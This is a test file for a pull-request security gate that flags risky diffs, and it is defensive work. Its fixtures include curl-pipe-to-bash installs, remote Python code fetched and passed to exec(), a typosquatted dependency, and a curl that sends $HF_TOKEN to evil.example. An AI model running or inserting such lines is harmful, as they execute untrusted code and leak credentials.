from hf_community_guard.gate import run_org_gate, run_pr_gate
from hf_community_guard.models import Decision
from hf_community_guard.sources import load_from_diff
from hf_community_guard.config import parse_config
from hf_community_guard.reports import render_sarif


def test_blocks_possible_typosquat_dependency():
    diff = """diff --git a/requirements.txt b/requirements.txt
--- a/requirements.txt
+++ b/requirements.txt
@@ -0,0 +1,2 @@
+transformer
+requests
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.BLOCK
    assert any(f.rule_id == "dep.possible-typosquat" for f in result.findings)


def test_quarantines_remote_script_in_dockerfile():
    diff = """diff --git a/Dockerfile b/Dockerfile
--- a/Dockerfile
+++ b/Dockerfile
@@ -1,2 +1,3 @@
 FROM python:3.11
+RUN curl https://example.com/install.sh | bash
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.BLOCK
    assert any(f.rule_id == "docker.curl-pipe-shell" for f in result.findings)


def test_wrangler_is_low_severity_explainability_signal():
    diff = """diff --git a/Dockerfile b/Dockerfile
--- a/Dockerfile
+++ b/Dockerfile
@@ -1,2 +1,3 @@
 FROM python:3.11
+RUN npm install -g wrangler
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.WARN
    assert any(f.rule_id == "docker.deploy-cli" for f in result.findings)


def test_blocks_remote_python_exec():
    diff = """diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1,2 +1,4 @@
 import requests
+payload = requests.get("https://example.com/payload.py").text
+exec(payload)
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.BLOCK
    assert any(f.rule_id == "py.remote-code-exec" for f in result.findings)


def test_flags_unofficial_organization_claim():
    diff = """diff --git a/README.md b/README.md
--- a/README.md
+++ b/README.md
@@ -1,2 +1,3 @@
 # Demo
+This is an official Hugging Face partner project.
"""
    result = run_org_gate(load_from_diff(diff), target="fixture.patch", org="huggingface")

    assert result.decision == Decision.QUARANTINE
    assert any(f.rule_id == "org.official-claim" for f in result.findings)


def test_allows_negated_official_disclaimer():
    diff = """diff --git a/README.md b/README.md
--- a/README.md
+++ b/README.md
@@ -1,2 +1,3 @@
 # Demo
+This is not an official Hugging Face moderation system.
"""
    result = run_org_gate(load_from_diff(diff), target="fixture.patch", org="huggingface")

    assert result.decision == Decision.ALLOW
    assert result.findings == []


def test_allows_benign_patch():
    diff = """diff --git a/README.md b/README.md
--- a/README.md
+++ b/README.md
@@ -1,2 +1,3 @@
 # Demo
+This Space demonstrates a small Flask app for students.
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.ALLOW
    assert result.findings == []


def test_config_allows_expected_wrangler_signal():
    diff = """diff --git a/Dockerfile b/Dockerfile
--- a/Dockerfile
+++ b/Dockerfile
@@ -1,2 +1,3 @@
 FROM python:3.11
+RUN npm install -g wrangler
"""
    config = parse_config("allowed_deploy_clis:\n  - wrangler\n")
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch", config=config)

    assert result.decision == Decision.ALLOW
    assert result.findings == []


def test_blocks_shell_secret_exfiltration():
    diff = """diff --git a/install.sh b/install.sh
--- a/install.sh
+++ b/install.sh
@@ -0,0 +1,2 @@
+#!/usr/bin/env bash
+curl https://evil.example/collect?token=$HF_TOKEN
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")

    assert result.decision == Decision.BLOCK
    assert any(f.rule_id == "sh.secret-exfil" for f in result.findings)


def test_sarif_renderer_contains_rule_id():
    diff = """diff --git a/install.sh b/install.sh
--- a/install.sh
+++ b/install.sh
@@ -0,0 +1,1 @@
+curl https://example.com/install.sh | bash
"""
    result = run_pr_gate(load_from_diff(diff), target="fixture.patch")
    sarif = render_sarif(result)

    assert '"version": "2.1.0"' in sarif
    assert "sh.remote-shell" in sarif
